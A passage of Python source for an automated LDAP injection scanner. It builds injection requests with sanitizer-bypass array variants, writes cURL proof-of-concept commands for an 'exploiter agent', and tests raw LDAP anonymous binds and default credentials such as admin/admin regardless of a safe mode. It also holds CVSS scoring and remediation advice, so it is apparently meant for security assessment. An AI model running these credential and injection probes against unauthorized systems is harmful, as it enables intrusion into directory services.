    if any(k in nl for k in ("dn", "base")):
        return f"cn=base{suffix},dc=test,dc=invalid"
    return f"val{suffix}"


def build_safe_data(params: List[str],
                     randomize: bool = True) -> Dict[str, str]:
    """Build safe parameter dict. Randomized for baseline, deterministic for replay."""
    suffix = str(random.randint(1000, 9999)) if randomize else "8472"
    return {p: safe_val(p, suffix) for p in params}


# FIX 4: In build_injection_data — ensure password field
# always gets a non-empty value on auth endpoints

def build_injection_data(ep: Endpoint,
                          inject_param: str,
                          inject_value: str,
                          suffix: str = "8472") -> Dict[str, str]:
    if ep.default_params:
        data = dict(ep.default_params)
    else:
        data = {p: safe_val(p, suffix) for p in ep.params}
    for p in ep.params:
        if p not in data:
            data[p] = ""
        # Ensure password-type params always have non-empty value
        # Empty password causes server to reject before LDAP query runs
        if (p != inject_param
                and p.lower() in ("password","pass","pwd","pin")
                and not data[p]):
            data[p] = f"TestPass{suffix}"   # deterministic non-empty
    data[inject_param] = inject_value
    return data


def build_array_injection_data(ep: Endpoint,
                               inject_param: str,
                               inject_value: str,
                               suffix: str = "8472") -> List[Dict[str, str]]:
    """
    Build both flat and array-style injection data variants (G1).
    Returns list of data dictionaries to try:
      - Flat: {param: payload}
      - Array: {param[]: payload, param[0]: payload, param[1]: payload}
    """
    base = build_injection_data(ep, inject_param, inject_value, suffix)
    variants = [base]
    
    # Array-style variants (catches index-based sanitizer bypasses)
    array_variants = {
        f"{inject_param}[]": inject_value,
        f"{inject_param}[0]": inject_value,
        f"{inject_param}[1]": inject_value,   # index 1 — often skipped by sanitizers
    }
    variants.append(array_variants)
    return variants


def finding_id() -> str:
    """Generate unique finding identifier."""
    return f"Agent389-{uuid.uuid4().hex[:8].upper()}"


def build_curl_poc(ep: Endpoint, param: str, payload: str,
                   cookies: Optional[Dict[str, str]] = None,
                   extra_headers: Optional[Dict[str, str]] = None) -> str:
    """
    V7 FIX: Build a complete cURL PoC that includes session cookies and headers.
    Old version only built bare URL — could not reproduce findings that require auth cookies.
    """
    safe_pl = quote(payload, safe="")
    cookie_str = ""
    if cookies:
        cookie_str = " -b '" + "; ".join(f"{k}={v}" for k, v in cookies.items()) + "'"
    header_str = " -H 'Content-Type: application/x-www-form-urlencoded'"
    if extra_headers:
        for k, v in extra_headers.items():
            header_str += f" -H '{k}: {v}'"
    if ep.use_json:
        header_str = " -H 'Content-Type: application/json'"
    if ep.method.upper() == "POST":
        if ep.use_json:
            body = json.dumps({param: payload})
            return (f"curl -sk -X POST '{ep.url}'"
                    f"{cookie_str}{header_str}"
                    f" -d '{body}'")
        return (f"curl -sk -X POST '{ep.url}'"
                f"{cookie_str}{header_str}"
                f" -d '{param}={safe_pl}'")
    return f"curl -sk '{ep.url}?{param}={safe_pl}'{cookie_str}"


def build_raw_request(ep: Endpoint, param: str, payload: str) -> str:
    """Build raw HTTP request string for exploiter agent."""
    parsed = urlparse(ep.url)
    host   = parsed.netloc
    path   = parsed.path or "/"
    if ep.method.upper() == "POST":
        data = build_injection_data(ep, param, payload, suffix="8472")
        body = urlencode(data)
        return (f"POST {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n\r\n"
                f"{body}")
    qs = urlencode({param: payload})
    return (f"GET {path}?{qs} HTTP/1.1\r\n"
            f"Host: {host}\r\n\r\n")


def severity_from_score(score: float,
                         has_auth_bypass: bool = False,
                         has_error: bool = False) -> Tuple[Severity, str]:
    """
    Map detection score to severity with reason string.
    Auth bypass is always CRITICAL regardless of score.
    """
    if has_auth_bypass:
        return Severity.CRITICAL, "Authentication bypass confirmed"
    if has_error and score >= 3.5:
        return Severity.HIGH, "LDAP error disclosure with high signal score"
    if score >= 5.0:
        return Severity.CRITICAL, "Multiple high-confidence signals confirmed"
    if score >= 3.5:
        return Severity.HIGH, "Strong multi-signal detection"
    if score >= 2.0:
        return Severity.MEDIUM, "Moderate signal with verification confirmed"
    return Severity.LOW, "Low-confidence signal, candidate for manual review"


def apex_domain(url: str) -> str:
    """Extract apex domain from URL for LDAP DC components."""
    try:
        host = urlparse(url).hostname or url
        parts = host.split(".")
        if len(parts) >= 2:
            return ".".join(parts[-2:])
        return host
    except Exception:
        return url


def domain_to_dc(domain: str) -> str:
    """Convert apex domain to LDAP DC string: example.com → dc=example,dc=com"""
    return ",".join(f"dc={part}" for part in domain.split(".") if part)


# ── CVSS v3.1 Vector Mapping (v3.0 §10.1) ────────────────────────────────────

_TECHNIQUE_TO_FAMILY = {
    "auth_bypass": "bypass", "ad_bypass": "bypass", "ol_bypass": "bypass",
    "spring_ldap": "bypass", "shiro_ldap": "bypass", "adsi_bypass": "bypass",
    "or_chain": "bypass", "null_byte": "bypass", "url_encoded": "bypass",
    "bool_true": "boolean", "bool_false": "boolean", "bool_enum": "boolean",
    "structural": "probe", "syntax": "probe", "wildcard": "probe",
    "oob_referral": "oob", "dn_inject": "dn_inject",
    "attr_harvest": "attr_harvest", "attr_inject": "attr_inject",
    "ad_enum": "enum", "ol_enum": "enum",
    "waf_url": "waf_bypass", "waf_hex": "waf_bypass",
    "second_order": "second_order",
    "cve_shiro": "bypass", "cve_spring": "bypass", "cve_null": "bypass",
    "cve_ldap3": "bypass", "cve_log4shell": "oob",
    "cve_nss": "bypass", "cve_nopac": "bypass", "cve_jboss": "bypass",
    "cve_manage": "bypass", "cve_vmware": "bypass", "cve_cisco": "bypass",
    "cve_openfire": "bypass", "cve_citrix": "bypass", "cve_confluence": "bypass",
}

_CVSS_VECTORS = {
    # family → (vector_string, base_score)
    "bypass":       ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N", 9.1),
    "boolean":      ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", 7.5),
    "probe":        ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N", 5.3),
    "oob":          ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N", 8.6),
    "dn_inject":    ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N", 8.2),
    "attr_harvest": ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", 7.5),
    "attr_inject":  ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N", 8.2),
    "enum":         ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N", 5.3),
    "waf_bypass":   ("CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N", 7.4),
    "second_order": ("CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N", 7.4),
}


def assign_cvss(
    severity_name: str,
    technique: str,
    requires_auth: bool = False,
    has_auth_bypass: bool = False,
) -> Tuple[str, float]:
    """
    Map finding to CVSS v3.1 vector string and base score (v3.0).
    Returns (vector_string, base_score).
    """
    family = _TECHNIQUE_TO_FAMILY.get(technique, technique.split("_")[0])
    vec, score = _CVSS_VECTORS.get(family, ("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N", 5.3))

    # Adjustments
    if has_auth_bypass:
        vec = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N"
        score = max(score, 9.1)
    if requires_auth and "/PR:N/" in vec:
        vec = vec.replace("/PR:N/", "/PR:L/")
        score = max(score - 0.5, 0.0)

    return vec, round(score, 1)


# ── Per-Framework Remediation Guidance (v3.0 §10.2) ──────────────────────────

_REMEDIATION = {
    "spring": (
        "1. Replace LdapTemplate.search() with parameterized LdapQueryBuilder.\n"
        "2. Use Spring Security's LdapAuthenticationProvider with bind authentication.\n"
        "3. Apply @Valid annotations on all user-facing DTO fields.\n"
        "4. Enable Spring Security CSRF protection.\n"
        "5. Set spring.ldap.base and spring.ldap.filter as server-side constants."
    ),
    "aspnet": (
        "1. Replace DirectorySearcher.Filter string concatenation with SearchFilter.And().\n"
        "2. Use System.DirectoryServices.AccountManagement (PrincipalContext) API.\n"
        "3. Apply input validation via DataAnnotations [RegularExpression].\n"
        "4. Enable request validation in web.config.\n"
        "5. Use parameterized LDAP queries via LdapConnection.SendRequest()."
    ),
    "shiro": (
        "1. Update to Apache Shiro >= 1.7.1 to patch CVE-2016-4437.\n"
        "2. Configure JndiLdapRealm with bind-authentication only.\n"
        "3. Use Shiro's built-in LdapContextFactory with pooling.\n"
        "4. Apply input sanitization in custom AuthorizingRealm."
    ),
    "java": (
        "1. Use javax.naming.directory.SearchControls with OBJECT_SCOPE.\n"
        "2. Escape all user input with JNDI SearchFilter escaping.\n"
        "3. Apply LDAP filter syntax validation before query construction.\n"
        "4. Use connection pooling via com.sun.jndi.ldap.connect.pool.\n"
        "5. Disable JNDI lookup in logging frameworks (log4j2.formatMsgNoLookups=true)."
    ),
    "php": (
        "1. Use ldap_escape() (PHP >= 5.6) for all user input in filters.\n"
        "2. Replace ldap_search() filter concatenation with parameterized builds.\n"
        "3. Validate input against ^[a-zA-Z0-9._-]+$ before LDAP operations.\n"
        "4. Use PHP-LDAP connection binding with service accounts only."
    ),
    "python": (
        "1. Use python-ldap's filter.escape_filter_chars() for input sanitization.\n"
        "2. Replace string formatting in search filters with ldap3 abstraction layer.\n"
        "3. Validate input with re.match(r'^[a-zA-Z0-9._@-]+$', user_input).\n"
        "4. Use SASL EXTERNAL or GSSAPI authentication instead of simple bind."
    ),
    "generic": (
        "1. Parameterize all LDAP filter construction — never concatenate user input.\n"
        "2. Apply allowlist input validation (alphanumeric + limited special chars).\n"
        "3. Escape LDAP metacharacters: * ( ) \\ / NUL using RFC 4515 §3.\n"
        "4. Use bind authentication with service accounts (not user-supplied DNs).\n"
        "5. Implement rate limiting and account lockout detection.\n"
        "6. Enable LDAP audit logging on the directory server.\n"
        "7. Restrict LDAP service account permissions to read-only on required OUs."
    ),
}


def get_remediation(framework: str) -> str:
    """Return framework-specific remediation guidance (v3.0)."""
    fw = framework.lower() if framework else "generic"
    return _REMEDIATION.get(fw, _REMEDIATION["generic"])


def now_iso() -> str:
    """Current timestamp in ISO 8601 UTC format."""
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")

# ═══════════════════════════════════════════════════════════════════════════════
# §8  ADAPTIVE BUDGET MANAGER
# ═══════════════════════════════════════════════════════════════════════════════

class AdaptiveBudgetManager:
    """
    Three-mode adaptive budget allocation with emergency reserve pool.

    Mode A — Minimal:    < 8 endpoints, no LDAP signals — 300 requests
    Mode B — Standard:   Default                        — 800 requests
    Mode C — High-Value: LDAP signals or ports open     — scales dynamically

    Pool ratios per mode:
                     A      B      C
      tier0_qualify  10%    10%    8%
      discovery      15%    12%    10%
      injection      50%    45%    42%
      verification   20%    28%    33%
      emergency       5%     5%     7%

    Emergency pool: drawn by verifier when active signal confirmed.
    Tier 0 pool: separate from injection — qualifying probes always run.
    Budget donation: unused pools flow forward to injection only.
    Per-endpoint floor: 15 injection requests guaranteed per qualified endpoint.
    """

    # Pool names
    POOL_TIER0        = "tier0_qualify"
    POOL_DISCOVERY    = "discovery"
    POOL_INJECTION    = "injection"
    POOL_VERIFICATION = "verification"
    POOL_EMERGENCY    = "emergency"

    # Ratios per mode [tier0, discovery, injection, verification, emergency]
    _RATIOS: Dict[str, List[float]] = {
        BudgetMode.MINIMAL.value:    [0.18, 0.15, 0.45, 0.17, 0.05],    # ← C2.5: Increased tier0 from 0.10 to 0.18
        BudgetMode.STANDARD.value:   [0.18, 0.12, 0.40, 0.25, 0.05],    # ← C2.5: Increased tier0 from 0.10 to 0.18
        BudgetMode.HIGH_VALUE.value: [0.16, 0.10, 0.38, 0.30, 0.06],    # ← C2.5: Increased tier0 from 0.08 to 0.16
    }

    # Base totals per mode
    _BASE_TOTALS: Dict[str, int] = {
        BudgetMode.MINIMAL.value:    300,
        BudgetMode.STANDARD.value:   800,
        BudgetMode.HIGH_VALUE.value: 1500,
    }

    # Per-endpoint injection floor (both auth states)
    _EP_FLOOR = 15

    def __init__(self, cfg: ScanConfig):
        self._cfg       = cfg
        self._lock      = threading.Lock()
        self._mode      = BudgetMode.STANDARD
        self._total     = cfg.request_budget
        self._pools:    Dict[str, int] = {}
        self._used:     Dict[str, int] = {}
        self._donated:  Dict[str, int] = defaultdict(int)
        self._ep_floors_reserved = 0
        self._signal_active      = False
        self._initialized        = False
        self._pre_init_burned    = 0

    # ── Mode Selection ────────────────────────────────────────────────────────

    def select_mode(self,
                    endpoint_count: int,
                    ldap_signals_found: bool,
                    ldap_ports_open: bool,
                    waf_detected: bool) -> BudgetMode:
        """
        Auto-select budget mode from target profile.
        Called after Phase 0 + Phase 1 complete.
        """
        is_high_value = (
            ldap_signals_found
            or ldap_ports_open
            or waf_detected
            or endpoint_count >= 20
        )
        is_minimal = (
            endpoint_count < 8
            and not ldap_signals_found
            and not ldap_ports_open
            and not waf_detected
        )

        if is_high_value:
            self._mode = BudgetMode.HIGH_VALUE
        elif is_minimal:
            self._mode = BudgetMode.MINIMAL
        else:
            self._mode = BudgetMode.STANDARD

        budget_msg(f"Budget mode: {self._mode.value} "
                   f"(endpoints={endpoint_count} "
                   f"ldap_signals={ldap_signals_found} "
                   f"ports_open={ldap_ports_open} "
                   f"waf={waf_detected})")
        return self._mode

    def initialize(self,
                   qualified_endpoint_count: int,
                   mode: Optional[BudgetMode] = None) -> None:
        """
        Allocate pools. Called after mode selection and endpoint count known.
        Total budget scales dynamically in Mode C:
          max(1500, qualified_endpoints × 35)
        """
        if mode:
            self._mode = mode

        mode_key = self._mode.value
        base_total = self._BASE_TOTALS[mode_key]

        # Mode C dynamic scaling
        if self._mode == BudgetMode.HIGH_VALUE:
            dynamic_total = max(
                base_total,
                qualified_endpoint_count * 35
            )
            # Respect user-configured ceiling if set explicitly
            if self._cfg.request_budget != 800:
                self._total = min(dynamic_total, self._cfg.request_budget)
            else:
                self._total = dynamic_total
        else:
            self._total = min(base_total, self._cfg.request_budget)

        # Deduct pre-initialization spending from the total before allocation
        with self._lock:
            self._total = max(1, self._total - self._pre_init_burned)

        # Reserve per-endpoint floors from injection pool
        floors_needed = qualified_endpoint_count * self._EP_FLOOR
        ratios = self._RATIOS[mode_key]
        pool_names = [
            self.POOL_TIER0,
            self.POOL_DISCOVERY,
            self.POOL_INJECTION,
            self.POOL_VERIFICATION,
            self.POOL_EMERGENCY,
        ]

        with self._lock:
            for name, ratio in zip(pool_names, ratios):
                self._pools[name] = max(1, int(self._total * ratio))
                self._used[name]  = 0

            # Ensure injection pool can cover all floors
            inj_pool = self._pools[self.POOL_INJECTION]
            if floors_needed > inj_pool:
                # Trim qualified endpoint set instead of exceeding budget
                max_eps = inj_pool // self._EP_FLOOR
                self._ep_floors_reserved = max_eps * self._EP_FLOOR
                budget_msg(
                    f"Budget floor trimming: "
                    f"can guarantee floor for {max_eps}/{qualified_endpoint_count} "
                    f"endpoints"
                )
            else:
                self._ep_floors_reserved = floors_needed

            self._initialized = True

        budget_msg(
            f"Budget initialized: total={self._total} "
            f"mode={mode_key} "
            f"pools={self.status()}"
        )

    # ── Acquisition ───────────────────────────────────────────────────────────

    def _acquire(self, pool: str, count: int = 1) -> bool:
        with self._lock:
            if not self._initialized:
                # Pre-initialization flat-budget mode.
                # Pools don't exist yet — use request_budget as a single ceiling.
                pre_used = sum(self._used.values())
                if pre_used + count <= self._cfg.request_budget:
                    self._used[pool] = self._used.get(pool, 0) + count
                    self._pre_init_burned += count
                    return True
                return False
            # Post-initialization: pool-specific budgets
            if self._used[pool] + count <= self._pools[pool]:
                self._used[pool] += count
                return True
            return False

    def acquire_tier0(self)        -> bool: return self._acquire(self.POOL_TIER0)
    def acquire_discovery(self)    -> bool: return self._acquire(self.POOL_DISCOVERY)
    def acquire_injection(self)    -> bool: return self._acquire(self.POOL_INJECTION)
    def acquire_verification(self) -> bool: return self._acquire(self.POOL_VERIFICATION)

    def acquire_emergency(self) -> bool:
        """
        [V15 E7] Emergency budget — only available when active signal confirmed.
        Now surfaces usage to user for budget transparency.
        """
        if not self._signal_active:
            return False
        result = self._acquire(self.POOL_EMERGENCY)
        if result:
            used_emerg = self._used.get(self.POOL_EMERGENCY, 0)
            total_emerg = self._pools.get(self.POOL_EMERGENCY, 0)
            # Warn at 50% and 90% emergency pool consumption
            if total_emerg > 0:
                pct = used_emerg / total_emerg
                if pct >= 0.90 and used_emerg % 5 == 0:
                    warn(f"[V15-E7] Emergency budget at {pct:.0%} "
                         f"({used_emerg}/{total_emerg}) — "
                         f"verification running on borrowed budget")
                elif pct >= 0.50 and used_emerg == int(total_emerg * 0.5):
                    budget_msg(f"[E7] Emergency pool 50% consumed "
                               f"({used_emerg}/{total_emerg})")
        return result

    def signal_active(self, active: bool) -> None:
        """
        Mark that an active signal is being verified.
        Unlocks emergency pool access.
        """
        with self._lock:
            self._signal_active = active

    def acquire_for_phase(self, phase: str) -> bool:
        """Unified acquisition by phase name string."""
        dispatch = {
            "tier0":        self.acquire_tier0,
            "discovery":    self.acquire_discovery,
            "injection":    self.acquire_injection,
            "verification": self.acquire_verification,
            "emergency":    self.acquire_emergency,
        }
        fn = dispatch.get(phase, self.acquire_injection)
        return fn()

    # ── Donation ──────────────────────────────────────────────────────────────

    def donate_unused(self, from_pool: str) -> int:
        """Transfer unused budget from a completed phase to injection pool."""
        if not self._initialized:          # guard — pools don't exist yet
            return 0
        with self._lock:
            unused = (self._pools.get(from_pool, 0)
                      - self._used.get(from_pool, 0))
            if unused > 0 and from_pool != self.POOL_INJECTION:
                self._pools[self.POOL_INJECTION] += unused
                self._pools[from_pool] = self._used.get(from_pool, 0)
                self._donated[from_pool] += unused
                budget_msg(
                    f"Donated {unused} from {from_pool} "
                    f"→ injection pool "
                    f"(injection now: {self._remaining(self.POOL_INJECTION)})"
                )
                return unused
        return 0

    def donate_all_unused_to_injection(self) -> int:
        """Donate all non-injection unused budget to injection pool."""
        total_donated = 0
        for pool in [self.POOL_TIER0,
                     self.POOL_DISCOVERY,
                     self.POOL_EMERGENCY]:
            total_donated += self.donate_unused(pool)
        return total_donated

    # ── Queries ───────────────────────────────────────────────────────────────

    def _remaining(self, pool: str) -> int:
        return self._pools.get(pool, 0) - self._used.get(pool, 0)

    def remaining(self, pool: str) -> int:
        with self._lock:
            return self._remaining(pool)

    def total_used(self) -> int:
        with self._lock:
            return sum(self._used.values())

    def total_remaining(self) -> int:
        with self._lock:
            return sum(
                self._remaining(p)
                for p in self._pools
            )

    def is_exhausted(self, pool: str) -> bool:
        with self._lock:
            return self._remaining(pool) <= 0

    def can_guarantee_floor(self, n_endpoints: int) -> bool:
        """Check if injection pool can cover the per-endpoint floor."""
        with self._lock:
            needed = n_endpoints * self._EP_FLOOR
            return self._remaining(self.POOL_INJECTION) >= needed

    def status(self) -> Dict[str, Dict[str, int]]:
        with self._lock:
            return {
                pool: {
                    "total":     self._pools[pool],
                    "used":      self._used[pool],
                    "remaining": self._remaining(pool),
                }
                for pool in self._pools
            }

    def log_status(self) -> str:
        s = self.status()
        parts = [
            f"{p[:3]}:{v['used']}/{v['total']}"
            for p, v in s.items()
        ]
        return f"Budget[{' | '.join(parts)}]"

    @property
    def mode(self) -> BudgetMode:
        return self._mode

    @property
    def total(self) -> int:
        return self._total

# ═══════════════════════════════════════════════════════════════════════════════
# §9  RAW LDAP PROTOCOL TESTING
# ═══════════════════════════════════════════════════════════════════════════════

# [removed 120 lines -- class LDAPPacketBuilder superseded by core/ldap_protocol.py]


# [removed 110 lines -- class LDAPResponseParser superseded by core/ldap_protocol.py]


class LDAPDirectTester:
    """
    Performs direct LDAP protocol testing over raw TCP sockets.
    Tests:
      1. Port availability (389, 636, 3268, 3269)
      2. Anonymous bind
      3. Null password bind
      4. Common weak credentials (both OpenLDAP and AD DN formats)
      5. RootDSE attribute exposure

    Credential testing always runs regardless of safe_mode.
    Both DN formats tested when server type is uncertain.
    """

    LDAP_PORTS  = [389, 636, 3268, 3269]
    LDAPS_PORTS = {636, 3269}

    # Common credentials: (description, dn_template, password)
    # {domain} replaced with apex domain, {dc} with DC string
    _CRED_PAIRS = [
        ("admin/admin",
         ["cn=admin,{dc}", "Administrator", "admin@{domain}"],
         "admin"),
        ("admin/password",
         ["cn=admin,{dc}", "Administrator", "admin@{domain}"],
         "password"),
        ("admin/empty",
         ["cn=admin,{dc}", "Administrator", "admin@{domain}"],
         ""),
        ("ldap/ldap",
         ["cn=ldap,{dc}", "ldap@{domain}"],
         "ldap"),
        ("manager/manager",
         ["cn=manager,{dc}", "manager@{domain}"],
         "manager"),
    ]

    def __init__(self, cfg: ScanConfig):
        self._cfg     = cfg
        self._timeout = min(cfg.timeout, 5)
        self._apex    = apex_domain(cfg.target)
        self._dc      = domain_to_dc(self._apex)

    def _connect(self, host: str, port: int,
                 use_tls: bool = False
                 ) -> Optional[socket.socket]:
        """Establish TCP connection to LDAP port."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(self._timeout)
            s.connect((host, port))
            if use_tls and port in self.LDAPS_PORTS:
                import ssl
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode    = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
                # ENHANCEMENT #12: Extract TLS certificate for fingerprinting
                self._extract_tls_fingerprint(s, host, port)
            return s
        except Exception:
            return None

    def _extract_tls_fingerprint(self, ssl_sock: socket.socket,
                                 host: str, port: int) -> None:
        """
        ENHANCEMENT #12: Extract and parse TLS certificate from LDAPS connection.
        Extracts CN, SAN, and other identifying attributes to reveal:
        - Internal domain names
        - Base DN structures
        - LDAP service account names
        Feeds findings into ServerTypeProfile for higher-confidence detection.
        """
        try:
            # Get certificate details
            cert_dict = ssl_sock.getpeercert()
            if not cert_dict:
                return
            
            cn = None
            san_list = []
            
            # Extract CN from subject
            subject = cert_dict.get("subject", [])
            for rdn in subject:
                for name_type, value in rdn:
                    if name_type == "commonName":
                        cn = value
                        break
            
            # Extract Subject Alternative Names
            for ext_type, ext_value in cert_dict.get("subjectAltName", []):
                if ext_type == "DNS":
                    san_list.append(ext_value)
            
            # Log certificate fingerprinting results
            if cn or san_list:
                findings = []
                if cn:
                    findings.append("CN: {}".format(cn))
                    # Check if CN reveals LDAP structure
                    if any(x in cn.lower() for x in ["ldap", "directory", "dc=", "cn="]):
                        findings.append("  → Reveals LDAP structure: {}".format(cn))
                
                if san_list:
                    findings.append("SANs: {}".format(", ".join(san_list)))
                    # Check for internal domains/service names
                    for san in san_list:
                        if any(x in san.lower() for x in ["internal", ".local", ".corp", "ldap"]):
                            findings.append("  → Internal domain hint: {}".format(san))
                
                verbose("TLS Fingerprint [{}:{}]: {}".format(host, port, "; ".join(findings)))
        except Exception:
            pass  # Certificate parsing is optional, don't fail connection on error

    def _send_recv(self, sock: socket.socket,
                   data: bytes,
                   max_recv: int = 4096) -> bytes:
        """Send LDAP PDU and receive response."""
        try:
            sock.sendall(data)
            return sock.recv(max_recv)
        except Exception:
            return b""

    def probe_port(self, host: str, port: int) -> Dict[str, Any]:
        """
        Probe a single LDAP port.
        Returns dict: open, is_ldap, tls, banner_hex
        """
        use_tls = port in self.LDAPS_PORTS
        sock = self._connect(host, port, use_tls)
        if sock is None:
            return {"port": port, "open": False,
                    "is_ldap": False, "tls": use_tls}
        pdu      = LDAPPacketBuilder.anonymous_bind(msg_id=1)
        response = self._send_recv(sock, pdu)
        sock.close()
        # Valid LDAP response starts with SEQUENCE (0x30)
        is_ldap = len(response) >= 7 and response[0] == 0x30
        return {
            "port":       port,
            "open":       True,
            "is_ldap":    is_ldap,
            "tls":        use_tls,
            "banner_hex": response[:16].hex() if response else "",
        }

    def test_anonymous_bind(self, host: str,
                             port: int) -> Optional[RawLDAPFinding]:
        """
        Test anonymous bind on confirmed LDAP port.
        Returns RawLDAPFinding if anonymous bind succeeds.
        """
        use_tls = port in self.LDAPS_PORTS
        sock    = self._connect(host, port, use_tls)
        if sock is None:
            return None
        pdu      = LDAPPacketBuilder.anonymous_bind(msg_id=1)
        response = self._send_recv(sock, pdu)
        sock.close()
        parsed = LDAPResponseParser.parse_bind_response(response)
        bind_msg(f"  Anonymous bind {host}:{port} → "
                 f"rc={parsed['result_code']} "
                 f"success={parsed['success']}")
        if parsed["success"] or parsed["result_code"] == 0:
            return RawLDAPFinding(
                host=host, port=port,
                finding_type="ANONYMOUS_BIND_ALLOWED",
                severity=Severity.CRITICAL,
                evidence=(
                    f"LDAP anonymous bind succeeded on {host}:{port}. "
                    f"Directory accessible without credentials. "
                    f"Exploiter agent can bypass web authentication entirely."
                ),
                server_type="generic",
            )
        return None

    def fetch_rootdse(self, host: str,
                      port: int) -> Dict[str, Any]:
        """
        Fetch RootDSE attributes to determine server type and base DNs.
        Many servers expose RootDSE to anonymous requests even when
        anonymous binds are otherwise restricted.
        """
        use_tls = port in self.LDAPS_PORTS
        sock    = self._connect(host, port, use_tls)
        if sock is None:
            return {}
        # First bind anonymously
        bind_pdu      = LDAPPacketBuilder.anonymous_bind(msg_id=1)
        bind_response = self._send_recv(sock, bind_pdu)
        parsed_bind   = LDAPResponseParser.parse_bind_response(bind_response)
        # Send RootDSE search regardless of bind result
        # (many servers answer RootDSE searches without full bind)
        search_pdu  = LDAPPacketBuilder.rootdse_search(msg_id=2)
        search_resp = self._send_recv(sock, search_pdu, max_recv=8192)
        sock.close()
        attrs = LDAPResponseParser.parse_rootdse_response(search_resp)
        # Detect server type from raw response string
        raw_str      = search_resp.decode("utf-8", errors="replace")
        server_type  = self._detect_server_type_from_rootdse(raw_str)
        bind_msg(f"  RootDSE {host}:{port} → "
                 f"server={server_type} "
                 f"attrs={list(attrs.keys())[:5]}")
        return {
            "server_type":  server_type,
            "attributes":   attrs,
            "raw_response": raw_str[:500],
            "bind_allowed": parsed_bind.get("success", False),
        }

    @staticmethod
    def _detect_server_type_from_rootdse(raw: str) -> str:
        """Determine LDAP server type from RootDSE response content."""
        if re.search(r"Active Directory|Microsoft|MSFT|"
                     r"forestFunctionality|domainFunctionality|"
                     r"sAMAccountName|DSID", raw, re.I):
            return LDAPServerType.AD.value
        if re.search(r"OpenLDAP|slapd|inetOrgPerson|"
                     r"posixAccount", raw, re.I):
            return LDAPServerType.OPENLDAP.value
        if re.search(r"389 Directory|Red Hat Directory|"
                     r"Fedora Directory|nsslapd", raw, re.I):
            return LDAPServerType.DS389.value
        if re.search(r"eDirectory|Novell|NDS", raw, re.I):
            return LDAPServerType.NOVELL.value
        return LDAPServerType.GENERIC.value

    def _build_dn_candidates(self,
                              dn_template: str,
                              server_type: str) -> List[str]:
        """
        Build DN candidates for credential testing.
        Both formats when uncertain, AD-only when confirmed AD.
        OpenLDAP format when uncertain (default) or confirmed OpenLDAP.
        """
        domain   = self._apex
        dc       = self._dc
        rendered = dn_template.format(domain=domain, dc=dc)

        # AD format: user@domain or DOMAIN\user or full UPN
        ad_variants = [
            rendered,
            rendered.replace(f",{dc}", f"@{domain}"),
        ]
        # OpenLDAP format: cn=user,dc=... (already rendered above)
        ol_variants = [rendered]

        if server_type == LDAPServerType.AD.value:
            return ad_variants
        elif server_type == LDAPServerType.OPENLDAP.value:
            return ol_variants
        else:
            # Unknown: try OpenLDAP format first (default),
            # then AD format
            seen  = set()
            both  = []
            for v in ol_variants + ad_variants:
                if v not in seen:
                    seen.add(v)
                    both.append(v)
            return both

    def test_weak_credentials(self, host: str, port: int,
                               server_type: str
                               ) -> Optional[RawLDAPFinding]:
        """
        Test common weak credentials against LDAP port.
        Always runs regardless of safe_mode.
        Tests both DN formats when server type is uncertain.
        Stops on first successful bind.
        """
        use_tls = port in self.LDAPS_PORTS

        for desc, dn_templates, password in self._CRED_PAIRS:
            for dn_template in dn_templates:
                dns = self._build_dn_candidates(dn_template, server_type)
                for bind_dn in dns:
                    sock = self._connect(host, port, use_tls)
                    if sock is None:
                        continue
                    pdu      = LDAPPacketBuilder.simple_bind(
                        bind_dn, password, msg_id=1)
                    response = self._send_recv(sock, pdu)
                    sock.close()
                    parsed   = LDAPResponseParser.parse_bind_response(response)
                    bind_msg(f"  Cred test {host}:{port} "
                             f"dn={bind_dn[:40]!r} "
                             f"pw={password!r} → "
                             f"rc={parsed['result_code']}")
                    if parsed["success"]:
                        return RawLDAPFinding(
                            host=host, port=port,
                            finding_type="WEAK_CREDENTIALS",
                            severity=Severity.CRITICAL,
                            evidence=(
                                f"LDAP bind succeeded with common credentials. "
                                f"Bind DN: {bind_dn!r}, "
                                f"Password: {repr(password) if password else '(empty)'}. "
                                f"Full directory access likely available."
                            ),
                            bind_dn=bind_dn,
                            bind_pw=password,
                            server_type=server_type,
                        )
        return None

    def run(self) -> Tuple[List[RawLDAPFinding], Dict[str, Any]]:
        """Wave 4: Expanded Phase 3 including schema and SASL (§6.4)."""
        host     = urlparse(self._cfg.target).hostname or self._cfg.target
        findings: List[RawLDAPFinding] = []
        intel:    Dict[str, Any]       = {
            "open_ports":   [],
            "server_type":  LDAPServerType.GENERIC.value,
            "rootdse_data": {},
            "anonymous_bind_allowed": False,
            "sasl_mechanisms": [],
            "schema_attributes": [],
            "password_policy": {}
        }

        # Phase 3a: Port discovery
        open_ports: List[Dict] = []
        for port in self.LDAP_PORTS:
            result = self.probe_port(host, port)
            if result["is_ldap"]:
                open_ports.append(result)
                intel["open_ports"].append(port)
                bind_msg(f"  LDAP port confirmed: {host}:{port} (TLS={result['tls']})")

        if not open_ports:
            info(f"  No LDAP ports open on {host}")
            return findings, intel

        primary_port = open_ports[0]["port"]
        use_tls      = primary_port in self.LDAPS_PORTS

        # Phase 3b: RootDSE fetch
